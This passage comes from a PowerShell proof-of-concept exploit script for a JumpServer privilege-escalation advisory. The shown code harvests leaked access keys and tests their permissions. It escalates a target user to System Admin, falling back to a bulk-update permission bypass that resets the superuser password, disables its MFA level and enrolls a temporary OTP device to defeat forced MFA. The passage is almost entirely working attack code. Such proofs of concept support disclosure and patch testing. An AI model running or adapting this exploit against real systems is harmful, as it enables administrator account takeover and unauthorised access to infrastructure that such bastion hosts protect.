    # On failure the bind view re-renders the form; on success it redirects to a
    # flash-message page and logs the pre-auth session out.
    $bindHtml = [string]$bindResponse.Content
    if ($bindHtml -match 'name="otp_code"') {
        throw "The generated OTP code was rejected while binding. Supply -MfaCode instead."
    }
    if ($bindHtml -match '(?i)already bound') {
        throw ("The admin '$Username' already has an OTP secret and it could not be " +
            "reset. Supply -MfaCode instead.")
    }

    Write-Host "  Bound a temporary OTP device for '$Username'." -ForegroundColor Green
    return [pscustomobject]@{
        Secret          = $secret
        ServerTime      = $serverTime
        LocalAnchorTime = $localAtServerTime
    }
}

# ---------------------------------------------------------------------------
# Admin password login with optional MFA challenge.
#
# JumpServer enforces MFA in the Django session, not in the Bearer token:
#   1. POST /authentication/auth/           -> marks auth_password in session,
#                                              returns {"error":"mfa_required"}
#   2. POST /authentication/mfa/challenge/  -> needs the SAME session cookie,
#                                              sets auth_mfa=1
#   3. POST /authentication/auth/ again     -> now returns {"token": ...}
# ---------------------------------------------------------------------------
function Connect-JSAdminSession {
    param(
        [string]$Username,
        [string]$Password,
        [string]$UserId = ""
    )

    $session = New-Object Microsoft.PowerShell.Commands.WebRequestSession
    $loginBody = @{ username = $Username; password = $Password } | ConvertTo-Json

    function Invoke-AdminLogin {
        try {
            $loginParams = @{
                Uri             = "$baseUrl/api/v1/authentication/auth/"
                Method          = "POST"
                ContentType     = "application/json"
                Body            = $loginBody
                WebSession      = $session
                UseBasicParsing = $true
            }
            $loginParams = Merge-JSSkipCertParam -Params $loginParams
            return Invoke-RestMethod @loginParams
        }
        catch {
            $status = $_.Exception.Response.StatusCode.value__
            Write-JSCertHint -Message $_.Exception.Message
            throw "Admin login failed (HTTP $status): $($_.ErrorDetails.Message)"
        }
    }

    $login = Invoke-AdminLogin
    if ($login.token) {
        return $login
    }

    if ($login.error -ne "mfa_required") {
        throw "Unexpected login response: $($login | ConvertTo-Json -Compress -Depth 5)"
    }

    $choices = @($login.data.choices)
    Write-Host "  Admin MFA required (choices: $($choices -join ', '))." -ForegroundColor Yellow

    $challengeCode = $MfaCode
    $challengeType = $MfaType
    $reloginBeforeChallenge = $false
    $otpBypass = $null

    if (-not $challengeCode) {
        if (-not $DisableAdminMfa) {
            throw "Admin account requires MFA. Re-run with -MfaCode <current OTP> or -DisableAdminMfa."
        }

        Write-Host "  Forced MFA ignores mfa_level=0; enrolling a temporary OTP device..." -ForegroundColor Yellow
        $otpBypass = New-JSAdminOtpBypass -Session $session -Username $Username -UserId $UserId
        $challengeType = "otp"
        $reloginBeforeChallenge = $true
    }

    if ($reloginBeforeChallenge) {
        # Binding the OTP device logs the pre-auth session out, so establish a
        # fresh password session before posting the challenge.
        $login = Invoke-AdminLogin
        if ($login.token) {
            return $login
        }
        if ($login.error -ne "mfa_required") {
            throw "Unexpected login response after OTP enrollment: $($login | ConvertTo-Json -Compress -Depth 5)"
        }
        $choices = @($login.data.choices)
        Write-Host "  MFA challenge ready (choices: $($choices -join ', '))." -ForegroundColor Yellow

        # Generate a fresh code now, projected onto the server clock captured at
        # enrollment time.
        $elapsed = ([DateTimeOffset]::UtcNow - $otpBypass.LocalAnchorTime).TotalSeconds
        $challengeCode = Get-JSTotpCode -Secret $otpBypass.Secret `
            -AtTime $otpBypass.ServerTime.AddSeconds($elapsed)
    }

    $challengeBody = @{ type = $challengeType; code = $challengeCode } | ConvertTo-Json
    try {
        $challengeParams = @{
            Uri             = "$baseUrl/api/v1/authentication/mfa/challenge/"
            Method          = "POST"
            ContentType     = "application/json"
            Body            = $challengeBody
            WebSession      = $session
            UseBasicParsing = $true
        }
        $challengeParams = Merge-JSSkipCertParam -Params $challengeParams
        Invoke-RestMethod @challengeParams | Out-Null
        Write-Host "  MFA challenge accepted." -ForegroundColor Green
    }
    catch {
        $status = $_.Exception.Response.StatusCode.value__
        Write-JSCertHint -Message $_.Exception.Message
        throw "MFA challenge failed (HTTP $status): $($_.ErrorDetails.Message)"
    }

    # Session now carries auth_mfa=1; repeat the login to get the Bearer token.
    $login = Invoke-AdminLogin
    if (-not $login.token) {
        throw "Login after MFA did not return a token: $($login | ConvertTo-Json -Compress -Depth 5)"
    }
    return $login
}

Write-Host "=========================================================="
Write-Host " JumpServer Privilege Escalation PoC"
Write-Host " JS-2026.09.09 / GHSA-6rp5-ff2m-qfrm"
Write-Host "=========================================================="

# 0. Manual key or auto-discovery
if (-not $AccessKeyID -and -not $AccessKeySecret) {
    Write-Host "[0/5] Auto-discovering access keys..."

    if (-not $Username -or -not $Password) {
        Write-Error "Provide -AccessKeyID/-AccessKeySecret, or -Username/-Password for auto-discovery."
        exit 1
    }

    try {
        $leakToken = Get-JSUserToken -Username $Username -Password $Password
        $leakedKeys = Get-JSLeakedKeys -Token $leakToken -Username $Username
    }
    catch {
        Write-Error $_.Exception.Message
        exit 1
    }

    if ($leakedKeys.Count -eq 0) {
        Write-Error "The leak returned no keys. The instance may be patched, or '$Username' has no visible keys. Supply -AccessKeyID/-AccessKeySecret manually."
        exit 1
    }

    $candidates = @($leakedKeys | Where-Object { $_.id -and $_.secret })
    if ($candidates.Count -eq 0) {
        Write-Error "The leak returned $($leakedKeys.Count) key(s) but no secrets. The instance may be patched. Supply -AccessKeyID/-AccessKeySecret manually."
        exit 1
    }

    Write-Host "  Leaked $($candidates.Count) key(s) with secrets; testing each..."
    $keyResults = @()
    foreach ($k in $candidates) {
        $keyResults += Test-JSKey -KeyID $k.id -KeySecret $k.secret
    }
    Show-JSKeyResults -Results $keyResults

    $capable = @($keyResults | Where-Object {
        $_.Works -and ($_.IsSuperuser -or $_.CanBindRole -or $_.CanChangeUser)
    })
    if ($capable.Count -eq 0) {
        Write-Host "  Warning: no working key has users.change_user or rbac.add_systemrolebinding; escalation will likely fail." -ForegroundColor Yellow
    }

    $chosenKey = Select-JSKey -Results $keyResults
    if (-not $chosenKey) {
        Write-Error "None of the leaked keys authenticated. Supply a valid -AccessKeyID/-AccessKeySecret."
        exit 1
    }

    $AccessKeyID = $chosenKey.KeyID
    $AccessKeySecret = $chosenKey.KeySecret
    Write-Host ""
    Write-Host "  Selected key: $($chosenKey.KeyID) (owner: $($chosenKey.Username))" -ForegroundColor Green
}
elseif ($AccessKeyID -and $AccessKeySecret) {
    Write-Host "[0/5] Testing the supplied access key..."
    $keyResults = @(Test-JSKey -KeyID $AccessKeyID -KeySecret $AccessKeySecret)
    Show-JSKeyResults -Results $keyResults

    if (-not $keyResults[0].Works) {
        Write-Error "The supplied access key did not authenticate. Check the ID/secret or whether the key is active."
        exit 1
    }
    if (-not ($keyResults[0].IsSuperuser -or $keyResults[0].CanBindRole -or $keyResults[0].CanChangeUser)) {
        Write-Host "  Warning: this key has neither users.change_user nor rbac.add_systemrolebinding; escalation will likely fail." -ForegroundColor Yellow
    }
    Write-Host "  Using supplied key: $AccessKeyID" -ForegroundColor Green
}
else {
    Write-Error "Provide both -AccessKeyID and -AccessKeySecret (or neither, with -Username/-Password for auto-discovery)."
    exit 1
}

# All keys usable for later steps, in the selected-key preference order.
$script:KeyCandidates = @($keyResults | Where-Object { $_.Works } | Sort-Object -Property @{
    Expression = { if ($_.IsSuperuser) { 0 } elseif ($_.CanBindRole) { 1 } elseif ($_.CanChangeUser -and $_.CanViewUser) { 2 } elseif ($_.CanChangeUser) { 3 } elseif ($_.CanViewUser) { 4 } else { 5 } }
})

if ($TestOnly) {
    Write-Host ""
    Write-Host "  -TestOnly set; stopping before escalation." -ForegroundColor Yellow
    Write-Host "=========================================================="
    exit 0
}

if (-not $TargetUsername) {
    Write-Error "-TargetUsername is required unless -TestOnly is used."
    exit 1
}

# 1. Verify caller
Write-Host ""
Write-Host "[1/5] Verifying caller authentication..."
$profile = Invoke-JSAPI -Method "GET" -Endpoint "/api/v1/users/profile/"
if (-not $profile) {
    Write-Error "Authentication failed. Check Key ID, Secret, or URL."
    exit 1
}
Write-Host "  Authenticated as: $($profile.username) (Superuser: $($profile.is_superuser))"

# 2. Find target
Write-Host "[2/5] Looking up target user '$TargetUsername'..."
$target = Get-JSUser -Username $TargetUsername
if (-not $target) {
    Write-Error "Could not find user '$TargetUsername' or lack users.view_user permission."
    exit 1
}
Write-Host "  Target ID: $($target.id)"
Write-Host "  Current roles: $((@($target.system_roles) | ForEach-Object { Get-JSRoleDisplayName -Role $_ }) -join ', ')"

# 3. Direct role assignment
Write-Host "[3/5] Attempting direct System Admin assignment..."
$alreadyAdmin = Test-IsSystemAdmin -User $target
if (-not $alreadyAdmin) {
    Invoke-JSAPI -Method "PATCH" -Endpoint "/api/v1/users/users/$($target.id)/" -Body @{
        system_roles = @($SystemAdminRole)
    } | Out-Null

    $target = Get-JSUser -Username $TargetUsername
    $alreadyAdmin = Test-IsSystemAdmin -User $target
}

if ($alreadyAdmin) {
    Write-Host "  Target is now System Admin." -ForegroundColor Green
}
else {
    Write-Host "  Direct assignment was dropped (caller lacks rbac.add_systemrolebinding)." -ForegroundColor Yellow
}

# 4. Admin takeover fallback
if (-not $alreadyAdmin) {
    if ($SkipAdminTakeover) {
        Write-Error "Direct assignment failed and -SkipAdminTakeover was set."
        exit 1
    }

    $changeKeys = @($script:KeyCandidates | Where-Object { $_.CanChangeUser })
    $canBulkUpdate = $changeKeys.Count -gt 0
    if (-not $canBulkUpdate) {
        Write-Error "No working key has users.change_user; cannot use the bulk-update fallback."
        exit 1
    }

    Write-Host "[4/5] Bulk-update object-permission bypass on '$AdminUsername'..."
    $adminUser = Get-JSUser -Username $AdminUsername
    if (-not $adminUser) {
        Write-Error "Could not find admin user '$AdminUsername'."
        exit 1
    }

    # Bulk PATCH is action "partial_bulk_update", which UserObjectPermission
    # does not cover, so the superuser object is writable.
    $bulkEntry = @{ id = $adminUser.id; password = $NewAdminPassword }
    if ($DisableAdminMfa) {
        $bulkEntry["mfa_level"] = 0
    }
    $bulkBody = @($bulkEntry)

    # Not every leaked key is equally privileged on every build; use the first
    # key that actually allows users.change_user.
    $bulkUri = "$baseUrl/api/v1/users/users/"
    $bulkOk = $false
    foreach ($k in $changeKeys) {
        $bulkHeaders = Get-JSAuthHeaders -Method "PATCH" -Uri $bulkUri -KeyID $k.KeyID -KeySecret $k.KeySecret
        $bulkParams = @{
            Uri             = $bulkUri
            Method          = "PATCH"
            Headers         = $bulkHeaders
            Body            = ConvertTo-Json -InputObject $bulkBody -Depth 10 -Compress
            UseBasicParsing = $true
            ErrorAction     = "Stop"
        }
        $bulkParams = Merge-JSSkipCertParam -Params $bulkParams
        try {
            Invoke-WebRequest @bulkParams | Out-Null
            $bulkOk = $true
            $AccessKeyID = $k.KeyID
            $AccessKeySecret = $k.KeySecret
            break
        }
        catch {
            $status = 0
            if ($_.Exception.Response) { $status = [int]$_.Exception.Response.StatusCode }
            Write-Warning "Bulk update with key $($k.KeyID) failed (HTTP $status)."
        }
    }
    if (-not $bulkOk) {
        Write-Error "Bulk password reset failed: every users.change_user key was rejected."
        exit 1
    }
    Write-Host "  Admin password reset to: $NewAdminPassword" -ForegroundColor Yellow
    if ($DisableAdminMfa) {
        Write-Host "  Admin mfa_level set to 0 (forced MFA may still apply)." -ForegroundColor Yellow
    }

    Write-Host "  Logging in as '$AdminUsername'..."
    try {
        $adminLogin = Connect-JSAdminSession -Username $AdminUsername -Password $NewAdminPassword -UserId $adminUser.id
    }
    catch {
        Write-Error $_.Exception.Message
        exit 1
    }
    Write-Host "  Admin session: is_superuser=$($adminLogin.user.is_superuser)"

    $adminHeaders = @{
        "Authorization" = "Bearer $($adminLogin.token)"
        "Accept"        = "application/json"
        "Content-Type"  = "application/json"
        "X-JMS-ORG"     = $OrgID
    }

    Write-Host "  Assigning System Admin role as administrator..."
    $roleBody = @{ system_roles = @($SystemAdminRole) } | ConvertTo-Json
    try {
        $roleParams = @{
            Uri             = "$baseUrl/api/v1/users/users/$($target.id)/"
            Method          = "PATCH"
            Headers         = $adminHeaders
            Body            = $roleBody
            UseBasicParsing = $true
        }
        $roleParams = Merge-JSSkipCertParam -Params $roleParams
        Invoke-WebRequest @roleParams | Out-Null
    }
    catch {
        Write-JSCertHint -Message $_.Exception.Message
        Write-Error "Role assignment failed: $($_.ErrorDetails.Message)"
        exit 1
    }

    $verifyParams = @{
        Uri             = "$baseUrl/api/v1/users/users/$($target.id)/"
        Headers         = $adminHeaders
        UseBasicParsing = $true
    }
    $verifyParams = Merge-JSSkipCertParam -Params $verifyParams
    $target = Invoke-RestMethod @verifyParams
    $alreadyAdmin = Test-IsSystemAdmin -User $target
}

# 5. Verify
Write-Host "[5/5] Verifying target state..."
if (-not $alreadyAdmin) {
    Write-Error "Target is still not System Admin."
    exit 1
}
Write-Host "  User        : $($target.username)"
Write-Host "  Superuser   : $($target.is_superuser)"
Write-Host "  System role : $((@($target.system_roles) | ForEach-Object { Get-JSRoleDisplayName -Role $_ }) -join ', ')" -ForegroundColor Green
Write-Host "=========================================================="
